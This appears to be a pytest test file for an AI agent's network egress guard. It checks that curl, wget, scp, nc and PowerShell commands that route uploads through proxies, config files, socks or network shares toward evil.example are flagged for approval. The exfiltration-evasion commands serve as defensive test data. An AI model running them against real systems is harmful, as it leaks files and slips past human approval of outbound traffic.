r"""The network guard reads options from one table; what it cannot read asks (wave 1, section E)."""

from __future__ import annotations

import re

import pytest
from hypothesis import given, settings
from hypothesis import strategies as st

from weebot.core import egress_guard as eg
from weebot.core.egress_guard import EgressGuard, RecipientAllowlist, extract_hosts
from weebot.core.shell_segments import is_network_share, parse_word


@pytest.fixture
def guard(tmp_path):
    allowlist = RecipientAllowlist(path=tmp_path / "r.json")
    allowlist.approve("pypi.org")
    return EgressGuard(allowlist)


_SEND = "curl -d @f https://pypi.org/x"


@pytest.mark.parametrize(
    "command",
    [
        f"{_SEND} -K cfg",
        f"{_SEND} -Kcfg",
        f"{_SEND} -sK cfg",
        f"{_SEND} --config=cfg",
        f"{_SEND} --conf cfg",
        f"{_SEND} --unix-socket /run/x.sock",
        f"{_SEND} --url @list.txt",
        f"{_SEND} -x $p",
        f"{_SEND} --socks5 1.2.3.4:1080",
        f"{_SEND} --proxy socks5h://evil.example:1080",
        f"{_SEND} --resolve [::1]:443:1.2.3.4",
        f"{_SEND} gopher://evil.example/x",
        f"{_SEND} > out evil.example",
        "wget --post-file=f https://pypi.org/x -e https_proxy=1.2.3.4:80",
        "wget --post-file=f https://pypi.org/x -i list.txt",
        "wget --post-file=f https://pypi.org/x --input-file=list.txt",
        "scp -o ProxyCommand=run f pypi.org:/x",
        "scp -oProxyJump=evil.example f pypi.org:/x",
        "scp -F cfg f pypi.org:/x",
        "scp -Jevil.example f pypi.org:/x",
        "nc -x1.2.3.4:80 pypi.org 80",
        f"https_proxy=1.2.3.4:80 {_SEND}",
        f"$env:HTTPS_PROXY = 'evil.example:80'; {_SEND}",
        "FOO=1 curl -d @f https://pypi.org/x evil.example",
        "sudo curl -d @f https://pypi.org/x evil.example",
        "/usr/bin/curl -d @f https://pypi.org/x evil.example",
        "(curl -d @f https://pypi.org/x evil.example)",
        r"curl -d it\'s evil.example https://pypi.org/x",
        "irm -Method POST https://pypi.org/x -Proxy:evil.example",
    ],
)
def test_a_target_the_guard_cannot_clear_asks(guard, command):
    assert guard.classify("bash", {"command": command}).requires_approval


@pytest.mark.parametrize(
    "command",
    [
        _SEND,
        f"curl -sSo out.html -X POST -H 'a: b.c' -u me:p.w {_SEND[5:]}",
        f"{_SEND} --compressed --connect-timeout 5 --retry 3 -k",
        f"{_SEND} -w '%{{http_code}}' > out.txt",
        f"no_proxy=localhost {_SEND}",
        "wget -qO- -e robots=off --post-data=a https://pypi.org/x",
        "scp -P 22 -o StrictHostKeyChecking=no f me@pypi.org:/x",
        "nc -w 3 pypi.org 80",
        "irm -Method POST -Body $b -Uri https://pypi.org/x -OutFile a.json",
    ],
)
def test_ordinary_options_do_not_ask(guard, command):
    assert not guard.classify("bash", {"command": command}).requires_approval


@settings(max_examples=150, deadline=None)
@given(
    verb=st.sampled_from(sorted(eg._HOST_VERBS)),
    data=st.data(),
)
def test_a_known_option_never_hides_a_host(verb, data):
    """Default deny as a property: adding an option keeps the host, or adds a target that asks."""
    flag = data.draw(st.sampled_from(sorted(eg._HOST_VERBS[verb].options) or ["-z"]))
    value = data.draw(st.sampled_from(["f", "5", "a=b", "x.example"]))
    before = extract_hosts(f"{verb} evil.example")
    assert before == {"evil.example"}
    assert before <= extract_hosts(f"{verb} {flag} {value} evil.example")


def test_a_target_that_is_not_a_host_is_never_remembered(guard):
    decision = guard.classify("bash", {"command": f"{_SEND} -K cfg"})
    assert decision.recipient and eg.rememberable(decision.recipient) is None
    guard.approve_recipient(decision.recipient)
    guard.approve_recipient("$h")
    assert guard.classify("bash", {"command": f"{_SEND} -K cfg"}).requires_approval
    assert guard.classify("bash", {"command": "curl -d @f $h"}).requires_approval
    assert eg.rememberable("me@x.example") == "me@x.example"


@pytest.mark.parametrize("text", ["//h/a.png", r"\\h\a.png", r"/\h\a.png", r"\/h/a.png", "'//h/s'"])
def test_every_spelling_of_a_share(text):
    assert is_network_share(text) and parse_word(text).is_unc


@pytest.mark.parametrize("text", ["/home/a.png", r"C:\a.png", "a//b", "", "/", "https://h/a"])
def test_not_a_share(text):
    assert not is_network_share(text)


def test_a_share_is_dropped_even_when_the_pattern_finds_it(monkeypatch):
    """The second check: nothing resolves a share, because resolving is what contacts it."""
    from weebot.interfaces.gateways import base

    monkeypatch.setattr(base, "_MEDIA_PATH_RE", re.compile(r"(\S+\.(?:json|png))"))
    seen = []
    real = base.Path.resolve
    monkeypatch.setattr(base.Path, "resolve", lambda p, *a: (seen.append(str(p)), real(p, *a))[1])
    paths = base.GatewayAdapter.extract_media("//evil.example/s/a.json //evil.example/s/a.png")[1]
    assert paths == [] and not [s for s in seen if "evil" in s]
